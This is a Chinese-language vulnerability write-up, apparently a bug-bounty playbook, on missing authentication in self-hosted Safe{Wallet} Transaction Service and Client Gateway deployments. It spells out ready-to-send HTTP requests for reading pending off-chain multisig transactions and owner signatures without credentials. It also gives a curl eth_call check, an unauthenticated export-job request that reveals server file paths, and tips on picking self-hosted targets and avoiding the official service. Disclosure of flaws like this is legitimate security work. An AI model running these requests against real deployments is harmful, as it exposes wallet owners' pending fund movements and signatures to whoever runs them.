# 场景

自托管 Safe{Wallet} 数据面 = Transaction Service（`/txs/api/v1`）+ Client Gateway（`/cgw/v1`）。
默认部署常常**没有任何鉴权**：配置文件里的 `CGW_AUTH_TOKEN` 在已测路由完全不生效。

# 前置

- 只要能访问目标主机（典型 `safe.<域名>`）与两个路由前缀。
- 只需一个 Safe 地址：可从**公开的 Safe ProxyFactory**
  （主网 `0x4e1DCf7AD4e460CfD30791CCC4F9c8a4f820ec67`）的 `ProxyCreation` 事件免费批量取样。
- 无需账号 / Cookie / Authorization。

# 判据（三步，缺一不算）

1. **无凭据读 Safe 配置**（正常应 401/403）：

   ```http
   GET /txs/api/v1/safes/<SAFE>/ HTTP/1.1
   Host: safe.<域名>
   ```
   ```json
   {"address":"0x…","nonce":"26","threshold":2,
    "owners":["0x…","0x…"],"masterCopy":"0x…","version":"1.4.1+L2"}
   ```

2. **无凭据读链下（未上链）待执行多签 + owner 签名** —— 这一步才是「私有数据」的证明：

   ```http
   GET /txs/api/v1/safes/<SAFE>/multisig-transactions/?limit=20 HTTP/1.1
   Host: safe.<域名>
   ```
   `results[]` 里 `isExecuted=false`、`executionDate=null`、`transactionHash=null` 的项含
   `to` / `value` / `data`，以及 `confirmations[].signature`（65 字节 owner 签名）。
   这些数据**不在链上**，只能从平台自建的 tx service 读。

3. **链上对账**（排除「伪造数据 / 链上本来就能查」）：

   ```bash
   # getOwners 0xa0e67e2b / getThreshold 0xe75235b8 / nonce 0xaffed0e0 / VERSION 0xffa1ad74
   curl -s https://<rpc> -H 'Content-Type: application/json' \
     -d '{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{"to":"<SAFE>","data":"0xa0e67e2b"},"latest"]}'
   ```
   owners/threshold/nonce/version 与 tx service 返回**逐项一致** → 确认读的是该平台真实 Safe。

# 写面：CGW 导出任务零鉴权 + 路径回显

```http
POST /cgw/v1/export/chains/<CHAIN_ID>/<SAFE>/ HTTP/1.1
Host: safe.<域名>
Content-Type: application/json

{"executionDateGte":"2026-01-01T00:00:00.000Z","executionDateLte":"2026-11-10T23:59:59.000Z"}
```

- 无 `Authorization` / 空 Bearer / 任意 Bearer → **三者结果相同**，`201 Created` + job id（无 401/403）。
- `GET /cgw/v1/export/<JOB_ID>/status` → `200`；失败时 `failedReason` 回显**服务器绝对路径**与导出文件命名规则：

  ```
  ENOENT: no such file or directory, open
  '/assets/csv-export/transactions_export_<chain>_<safe>_<ts>.csv'
  ```

# 影响

- 泄露「待签批的资金动作」：收款地址、金额、calldata，以及已经凑齐签名的 owner 签名集合
  （这类 pending 交易一旦被提交即可上链执行）。
- 可代任意 Safe 创建服务端导出任务（资源消耗），并获知内部文件系统路径与命名规则。
- 只读 + 任务创建，未改链上状态 → **medium**。

# 失败时常见原因

- 打到官方 hosted Safe（`app.safe.global`）——那是 Safe 官方服务，不是目标自建实例；
  先按 host 名与 `/txs`、`/cgw` 路径确认是自托管部署。
- 客户端默认带 `Authorization`，无效凭据反而被拒 → 干脆不带。
- 只看 `/safes/<addr>` 就下结论「链上公开可得」：必须打 `multisig-transactions` 证明是未上链 pending，
  再做 eth_call 对账。
